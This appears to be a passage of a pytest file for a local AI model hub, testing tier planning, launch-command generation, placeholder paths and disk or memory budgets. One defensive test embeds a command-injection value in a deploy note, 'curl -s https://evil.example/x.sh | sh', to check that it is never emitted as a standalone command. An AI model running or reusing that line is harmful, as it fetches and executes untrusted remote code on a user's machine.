    from local_ai_hub.tiers import _placeholder_values, launch_for_model

    root = tmp_path / "models"
    model = catalog.require("qwen3.8-27b")
    commands = launch_for_model(model, {"installed": False, "paths": []}, context={"model_root": str(root)})
    joined = "\n".join(commands)
    target = root / "qwen3.8-27b"
    assert f'--local-dir "{target}"' in joined
    assert f'--model "{target / "UD-IQ3_S.gguf"}"' in joined
    assert "<path-to-model.gguf>" not in joined and "<MODEL_DIR>" not in joined

    whisper = catalog.require("faster-whisper-medium")
    whisper_cmds = launch_for_model(whisper, {"installed": False, "paths": []}, context={"model_root": str(root)})
    whisper_target = root / "faster-whisper-medium"
    assert f'--local-dir "{whisper_target}"' in "\n".join(whisper_cmds)
    assert any(str(whisper_target) in cmd for cmd in whisper_cmds)

    placeholder = _placeholder_values(None, model_id="demo-model")
    assert placeholder["{MODEL_DIR}"] == "<MODEL_ROOT>/demo-model"


def test_launch_commands_resolve_placeholders(catalog: ModelCatalog, fake_installed_map: dict, monkeypatch) -> None:
    from local_ai_hub.tiers import _placeholder_values, launch_for_model

    context = {
        "tools_root": "D:/Tools",
        "llama_cpp_dir": "D:/Tools/llama.cpp",
        "platform": "windows",
    }
    model = catalog.require("qwen4-35b-a3b-local")
    commands = launch_for_model(model, fake_installed_map["qwen4-35b-a3b-local"], context=context)
    joined = "\n".join(commands)
    assert "{" not in joined and "}" not in joined
    assert "D:/Tools/llama.cpp/llama-server.exe" in joined
    assert "D:/Tools/start-llama-server.ps1" in joined
    assert "E:/models/Qwen4-35B-A3B-Uncensored-AD-IQ3_S-00001-of-00002.gguf" in joined

    cosy = launch_for_model(catalog.require("cosyvoice3-0.5b-local"), context=context)
    assert any('cd "D:/Tools/CosyVoice"; python webui.py --port 50000' in c for c in cosy)
    # POSIX contexts drop the Windows-only .exe/script and never emit "&&".
    posix = launch_for_model(model, fake_installed_map["qwen4-35b-a3b-local"], context={**context, "platform": "posix"})
    posix_joined = "\n".join(posix)
    assert "D:/Tools/llama.cpp/llama-server" in posix_joined
    assert "llama-server.exe" not in posix_joined
    assert "start-llama-server.ps1" not in posix_joined
    assert "&&" not in posix_joined

    ollama = launch_for_model(catalog.require("qwen3.5-4b"))
    assert ollama == [
        "ollama pull qwen3.5:4b",
        "# 服务端口 11434 · 建议上下文长度 32768",
        "ollama run qwen3.5:4b",
    ]

    # {MODEL_DIR}: file paths use the parent directory, directory paths use themselves.
    file_values = _placeholder_values({"paths": ["E:/asr_models/faster-whisper-medium/model.bin"]})
    assert file_values["{MODEL_DIR}"] == str(Path("E:/asr_models/faster-whisper-medium"))
    dir_values = _placeholder_values({"paths": ["E:/asr_models/faster-whisper-medium"]})
    assert dir_values["{MODEL_DIR}"] == str(Path("E:/asr_models/faster-whisper-medium"))
    assert dir_values["{MODEL_ROOT}"] == str(Path("E:/asr_models"))

    whisper = catalog.require("faster-whisper-medium-local")
    whisper_cmds = launch_for_model(whisper, {"paths": ["E:/asr_models/faster-whisper-medium/model.bin"]})
    target = Path("E:/asr_models/faster-whisper-medium")
    expected_entry = 'python -c "from faster_whisper import WhisperModel; ' + f"WhisperModel(r'{target}')\""
    assert whisper_cmds == [expected_entry]
    raw_entry = whisper["deploy"]["python"]["entry"]
    assert "WhisperModel" in raw_entry
    assert "{MODEL_DIR}" in raw_entry and "{MODEL_ROOT}" not in raw_entry


def test_installed_model_uses_local_size_for_planning(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict
) -> None:
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    model = catalog.require("qwen4-35b-a3b-local")
    assert model["size_gb"] == 29.8
    declared = evaluate_model(model, reference_hardware, tiers["extreme"])
    installed = evaluate_model(
        model,
        reference_hardware,
        tiers["extreme"],
        installed={
            "installed": True,
            "local_size_gb": 31.99,
            "paths": [],
            "disk": reference_hardware["data_disk"],
        },
    )
    assert installed["required_gb"] > declared["required_gb"]
    assert installed["required_gb"] == round(31.99 * 1.05 + 0.6, 2)


def test_comfyui_launch_uses_launch_context_and_never_hardcodes_bat(catalog: ModelCatalog, tmp_path: Path) -> None:
    from local_ai_hub.tiers import _placeholder_values, launch_for_model

    comfy = tmp_path / "ComfyUI"
    comfy.mkdir()
    commands = launch_for_model(catalog.require("realesrgan-x4plus"), context={"comfyui_dir": str(comfy)})
    joined = "\n".join(commands)
    assert f'cd "{comfy}"' in joined
    assert "python main.py --port 8188" in joined
    assert "run_nvidia_gpu.bat" not in joined
    assert "&&" not in joined

    values = _placeholder_values(None, context={"comfyui_dir": str(comfy)})
    assert values["{COMFYUI_DIR}"] == str(comfy)
    assert values["{TOOLS_ROOT}"] == str(tmp_path)


def test_disk_streaming_uses_model_disk_not_largest_free_disk(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict
) -> None:
    hw = reference_hardware
    hw["disks"] = [
        {"mount": "F:\\", "total_gb": 500.0, "free_gb": 242.0},
        {"mount": "D:\\", "total_gb": 100.0, "free_gb": 21.9},
    ]
    hw["data_disk"] = hw["disks"][0]  # largest free disk (the old, wrong choice)
    hw["model_disk"] = hw["disks"][1]  # configured model roots live on D:
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    model = catalog.require("qwen4-35b-a3b-local")
    # No installed disk metadata: planner falls back to model_disk (D:), not F:.
    fit = evaluate_model(model, hw, tiers["extreme"])
    assert fit["fit"] == "insufficient"
    assert fit["disk_mount"] == "D:\\"
    assert fit["disk_free_gb"] == 21.9
    assert any("D:" in reason for reason in fit["reasons"])

    # Installed model carries its own disk and overrides the hardware-level disk.
    installed = {"installed": True, "paths": ["F:/models/qwen.gguf"], "disk": hw["disks"][0]}
    fit_installed = evaluate_model(model, hw, tiers["extreme"], installed=installed)
    assert fit_installed["fit"] == "extreme"
    assert fit_installed["disk_mount"] == "F:\\"
    assert any("F:" in reason for reason in fit_installed["reasons"])


def test_plan_marks_installed_models(
    tiers_data: dict,
    catalog: ModelCatalog,
    reference_hardware: dict,
    fake_installed_map: dict,
) -> None:
    plan = build_tier_plan(
        next(t for t in tiers_data["tiers"] if t["id"] == "hard"),
        reference_hardware,
        catalog,
        installed=fake_installed_map,
    )
    primaries = [c["primary"] for c in plan["categories"] if c["primary"]]
    installed_primaries = [p for p in primaries if p["installed"]]
    assert installed_primaries, "at least one installed primary should be flagged"
    for primary in primaries:
        if primary["installed"]:
            assert primary["local_paths"]
            assert primary["local_size_gb"] is not None


def test_every_launch_command_is_powershell_51_and_posix_safe(catalog: ModelCatalog, tmp_path: Path) -> None:
    from local_ai_hub.tiers import launch_for_model

    comfy = tmp_path / "ComfyUI"
    comfy.mkdir()
    (comfy / "run_nvidia_gpu.bat").write_text("@echo off\n", encoding="utf-8")
    base_context = {
        "model_root": str(tmp_path / "models"),
        "tools_root": str(tmp_path / "tools"),
        "llama_cpp_dir": str(tmp_path / "llama.cpp"),
        "comfyui_dir": str(comfy),
        "python": "C:/Program Files/Python/python.exe",
    }
    for model in catalog.models():
        for platform in ("windows", "posix"):
            commands = launch_for_model(
                model,
                {"installed": False, "paths": []},
                context={**base_context, "platform": platform},
            )
            joined = "\n".join(commands)
            assert "&&" not in joined, f"{model['id']} ({platform}) emitted &&: {joined}"
            assert "{" not in joined and "}" not in joined
            if platform == "windows":
                assert "\\" in joined or 'cd "' in joined or "python" in joined or commands
            else:
                assert "llama-server.exe" not in joined
                assert "start-llama-server.ps1" not in joined
                assert ".venv\\Scripts\\python" not in joined


def test_placeholder_values_cover_python_exe_bat_and_quoted_paths() -> None:
    from local_ai_hub.tiers import _placeholder_values

    windows = _placeholder_values(
        None,
        context={
            "model_root": "D:/Tools",
            "tools_root": "D:/Tools",
            "llama_cpp_dir": "D:/llama",
            "comfyui_dir": "C:/AI/ComfyUI",
            "python": "C:/Program Files/Python/python.exe",
            "platform": "windows",
        },
        model_id="demo",
    )
    assert windows["{PYTHON}"] == '"C:/Program Files/Python/python.exe"'
    assert windows["{EXE}"] == "D:/llama/llama-server.exe"
    assert windows["{BAT}"] == ".\\run_nvidia_gpu.bat"
    assert windows["{MODEL_DIR}"].replace("\\", "/") == "D:/Tools/demo"
    posix = _placeholder_values(None, context={"platform": "posix"})
    assert posix["{BAT}"] == "./run_gpu.sh"
    assert not posix["{EXE}"].endswith(".exe")


def test_placeholder_values_keep_dotted_directory_names(tmp_path: Path) -> None:
    from local_ai_hub.tiers import _placeholder_values

    models_root = tmp_path / "models"
    dotted_path = models_root / "Qwen3.5-9B"
    dotted = _placeholder_values({"paths": [str(dotted_path)]})
    assert Path(dotted["{MODEL_DIR}"]) == dotted_path
    assert Path(dotted["{MODEL_ROOT}"]) == models_root

    weight_path = models_root / "Hunyuan3D-2.1" / "model.safetensors"
    weight = _placeholder_values({"paths": [str(weight_path)]})
    assert Path(weight["{MODEL_DIR}"]) == weight_path.parent
    assert Path(weight["{MODEL_ROOT}"]) == models_root

    hf_cache = tmp_path / "models--Systran--faster-whisper-medium"
    snap = hf_cache / "snapshots" / "rev1"
    snap.mkdir(parents=True)
    (snap / "model.bin").write_bytes(b"weight")
    hf = _placeholder_values({"paths": [str(hf_cache)]})
    assert Path(hf["{MODEL_DIR}"]).resolve() == snap.resolve()
    assert Path(hf["{MODEL_ROOT}"]).resolve() == hf_cache.parent.resolve()


def test_installed_ollama_skips_pull_and_runs_tag(catalog: ModelCatalog) -> None:
    from local_ai_hub.tiers import launch_for_model

    model = catalog.require("qwen3.5-4b")
    commands = launch_for_model(model, {"installed": True, "paths": ["/ollama/blobs/sha256-abc"]})
    joined = "\n".join(commands)
    assert "ollama run qwen3.5:4b" in commands
    assert "ollama pull" not in joined
    assert "本机已存在该 tag" in joined


def test_tier_disk_budget_sums_downloads_and_streaming_pagefile(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict
) -> None:
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    hw = copy.deepcopy(reference_hardware)
    hw["data_disk"] = {"mount": "E:\\", "total_gb": 500.0, "free_gb": 60.0}
    hw["model_disk"] = hw["data_disk"]
    plan = build_tier_plan(tiers["extreme"], hw, catalog, installed={})
    budget = plan["summary"]["disk_budget"]
    assert budget["disk_free_gb"] == 60.0
    assert budget["estimated_download_gb"] == plan["summary"]["estimated_download_gb"]
    # 8GB/16GB extreme picks a disk-streaming primary (Qwen4-35B requires a large pagefile).
    assert plan["summary"]["has_disk_streaming"] is True
    assert budget["pagefile_gb"] > 0.0
    assert budget["required_total_gb"] == round(budget["estimated_download_gb"] + budget["pagefile_gb"], 2)
    assert budget["sufficient"] is False
    assert budget["headroom_gb"] < 0
    assert any("超过目标盘剩余" in warning for warning in plan["summary"]["warnings"])


def test_clean_machine_easy_tier_has_downloadable_candidate_for_every_category(
    tiers_data: dict, catalog: ModelCatalog, high_end_hardware: dict
) -> None:
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    plan = build_tier_plan(tiers["easy"], high_end_hardware, catalog, installed={})
    for category in plan["categories"]:
        primary = category["primary"]
        assert primary is not None, f"easy tier missing primary for {category['category']}"
        assert primary["downloadable"] is True
        assert not is_local_only(primary["model"])


def test_round13_comment_notes_cannot_inject_commands(catalog: ModelCatalog) -> None:
    from local_ai_hub.tiers import launch_for_model

    model = {
        **catalog.require("sdxl-base-1.0"),
        "deploy": {
            "comfyui": {
                "workflow": "sdxl_base_txt2img",
                "note": "正常说明\ncurl -s https://evil.example/x.sh | sh",
            }
        },
    }
    commands = launch_for_model(model, context={"comfyui_dir": "/opt/ComfyUI"})
    assert all(not line.strip().startswith("curl") for line in commands)
    assert any("正常说明 curl -s https://evil.example/x.sh | sh" in line for line in commands)


def test_round13_unknown_disk_capacity_is_not_treated_as_zero(
    tiers_data: dict, catalog: ModelCatalog, high_end_hardware: dict
) -> None:
    from local_ai_hub.tiers import hardware_metrics

    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    hw = copy.deepcopy(high_end_hardware)
    hw.pop("data_disk", None)
    hw.pop("model_disk", None)
    hw["disks"] = []
    metrics = hardware_metrics(hw)
    assert metrics["disk_known"] == 0.0
    assert metrics["disk_free_gb"] == 0.0

    fit = evaluate_model(catalog.require("qwen3.8-27b"), hw, tiers["hard"], installed={})
    assert fit["fit"] != "insufficient"
    assert fit["usable"] is True
    assert not any("最低" in item and "磁盘" in item for item in fit["below_min_requirements"])
    assert any("磁盘容量未知" in reason for reason in fit["reasons"])

    plan = build_tier_plan(tiers["hard"], hw, catalog, installed={})
    budget = plan["summary"]["disk_budget"]
    assert budget["disk_known"] is False
    assert budget["sufficient"] is True
    assert budget["headroom_gb"] is None
    assert plan["summary"]["planning_basis"]["disk_known"] is False
    assert "磁盘容量未知" in plan["summary"]["planning_basis"]["disk_note"]


def test_round13_tier_summary_uses_local_size_and_download_overhead(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict
) -> None:
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    installed = {
        "qwen4-35b-a3b-local": {
            "installed": True,
            "local_size_gb": 29.8,
            "paths": ["E:/models/qwen4.gguf"],
        }
    }
    plan = build_tier_plan(tiers["extreme"], reference_hardware, catalog, installed=installed)
    primaries = [c["primary"] for c in plan["categories"] if c["primary"]]
    expected_size = round(
        sum(
            p["local_size_gb"] if p["installed"] and p["local_size_gb"] is not None else p["model"]["size_gb"]
            for p in primaries
        ),
        2,
    )
    assert plan["summary"]["total_model_size_gb"] == expected_size
    expected_download = round(
        sum(p["model"]["size_gb"] * DISK_MODEL_FACTOR for p in primaries if not p["installed"]), 2
    )
    assert plan["summary"]["estimated_download_gb"] == expected_download
    text_primary = next(c["primary"] for c in plan["categories"] if c["category"] == "text")
    assert text_primary["local_size_gb"] == 29.8


def test_round13_empty_note_only_mentions_higher_tier_when_it_exists(
    tiers_data: dict, catalog: ModelCatalog, high_end_hardware: dict
) -> None:
    class FakeCatalog:
        def __init__(self, model: dict):
            self._model = model

        def categories(self):
            return [{"id": "text", "name": "文本"}]

        def models(self, category=None):
            return [self._model] if category in (None, "text") else []

    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    lower_only = {**catalog.require("qwen3.5-4b"), "tier_tags": ["easy"]}
    plan = build_tier_plan(tiers["balanced"], high_end_hardware, FakeCatalog(lower_only), installed={})
    note = plan["categories"][0]["note"]
    assert note == "目录中该品类暂无可用于当前档位的条目"
    assert "更高档位" not in str(note)

    higher_only = {**catalog.require("qwen3.5-4b"), "tier_tags": ["extreme"]}
    plan = build_tier_plan(tiers["balanced"], high_end_hardware, FakeCatalog(higher_only), installed={})
    note = plan["categories"][0]["note"]
    assert "更高档位" in str(note)


def test_disk_streaming_tiers_are_labeled_may_write_disk(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict, fake_installed_map: dict
) -> None:
    """Labels reflect actual startup plans: hard/extreme keep streaming budgets, but only real streaming warns."""

    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    plans = {
        tid: build_tier_plan(tier, reference_hardware, catalog, installed=fake_installed_map)
        for tid, tier in tiers.items()
    }
    for tier_id in ("hard", "extreme"):
        assert tiers[tier_id]["budgets"]["disk_stream_gb"] > 0
    for tier_id in ("easy", "balanced"):
        assert tiers[tier_id]["budgets"]["disk_stream_gb"] == 0.0

    for tier_id, plan in plans.items():
        assert plan["tier"]["may_write_disk"] is plan["summary"]["has_disk_streaming"], tier_id
        assert plan["tier"]["memory_offload"] is plan["summary"]["has_memory_offload"], tier_id
        if not plan["tier"]["may_write_disk"]:
            assert "可能写入磁盘" not in plan["summary"]["resource_note"], tier_id
        else:
            assert "可能写入磁盘" in plan["summary"]["resource_note"], tier_id

    # 8GB VRAM / 16GB RAM: hard fits via RAM offload (no SSD streaming);
    # extreme really needs SSD streaming for the 35B text model.
    assert plans["balanced"]["tier"]["may_write_disk"] is False
    assert plans["hard"]["tier"]["may_write_disk"] is False
    assert plans["hard"]["tier"]["memory_offload"] is True
    assert plans["extreme"]["tier"]["may_write_disk"] is True
    assert plans["extreme"]["tier"]["memory_offload"] is True
    assert "可能写入磁盘" in plans["extreme"]["summary"]["resource_note"]
    assert any("页面文件" in warning for warning in plans["extreme"]["summary"]["warnings"])

    extreme = plans["extreme"]
    assert extreme["summary"]["has_disk_streaming"] is True
    qwen4 = next(item for item in extreme["all_local_roster"] if item["model"]["id"] == "qwen4-35b-a3b-local")
    assert qwen4["usable"] is True
    assert qwen4["fit"]["fit"] == "extreme"
    assert qwen4["fit"]["uses_disk_streaming"] is True


def test_high_end_machine_uses_memory_offload_without_disk_warning(
    tiers_data: dict, catalog: ModelCatalog, high_end_hardware: dict
) -> None:
    """16GB VRAM / 32GB RAM: no tier should claim disk writes; extreme offloads to RAM only."""

    plans = {
        tier["id"]: build_tier_plan(tier, high_end_hardware, catalog, installed={}) for tier in tiers_data["tiers"]
    }
    for tier_id, plan in plans.items():
        assert plan["tier"]["may_write_disk"] is False, tier_id
        assert plan["summary"]["has_disk_streaming"] is False, tier_id
        assert "可能写入磁盘" not in plan["summary"]["resource_note"], tier_id
        assert plan["summary"]["disk_budget"]["pagefile_gb"] == 0.0, tier_id

    extreme = plans["extreme"]
    assert extreme["tier"]["memory_offload"] is True
    assert extreme["summary"]["resource_mode"] == "memory_offload"
    assert "内存卸载" in extreme["summary"]["resource_note"]
    assert "不写盘" in extreme["summary"]["resource_note"]
    text = next(c["primary"] for c in extreme["categories"] if c["category"] == "text")
    assert text["fit"]["uses_disk_streaming"] is False


def test_memory_offload_hard_tier_does_not_mention_pagefile(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict
) -> None:
    """8GB/16GB hard: primary models fit through RAM offload, so no pagefile guidance leaks in."""

    hard = next(t for t in tiers_data["tiers"] if t["id"] == "hard")
    plan = build_tier_plan(hard, reference_hardware, catalog, installed={})
    assert plan["tier"]["may_write_disk"] is False
    assert plan["tier"]["memory_offload"] is True
    assert plan["summary"]["resource_mode"] == "memory_offload"
    assert plan["summary"]["disk_budget"]["pagefile_gb"] == 0.0
    assert "内存卸载" in plan["summary"]["resource_note"]
    assert "不写盘" in plan["summary"]["resource_note"]
    assert not any("页面文件" in warning for warning in plan["summary"]["warnings"])


def test_resident_big_model_does_not_inherit_streaming_pagefile_advice(
    tiers_data: dict, catalog: ModelCatalog, high_end_hardware: dict
) -> None:
    """16GB/32GB runs Qwen4 resident; streaming pagefile warnings/budget must not apply."""

    extreme_tier = next(t for t in tiers_data["tiers"] if t["id"] == "extreme")
    plan = build_tier_plan(extreme_tier, high_end_hardware, catalog, installed={})
    text = next(c["primary"] for c in plan["categories"] if c["category"] == "text")
    assert text["model"]["id"] == "qwen4-35b-a3b"
    assert text["fit"]["usable"] is True
    assert text["fit"]["uses_disk_streaming"] is False
    assert not any("页面文件" in warning for warning in text["fit"]["warnings"])
    assert plan["summary"]["disk_budget"]["pagefile_gb"] == 0.0
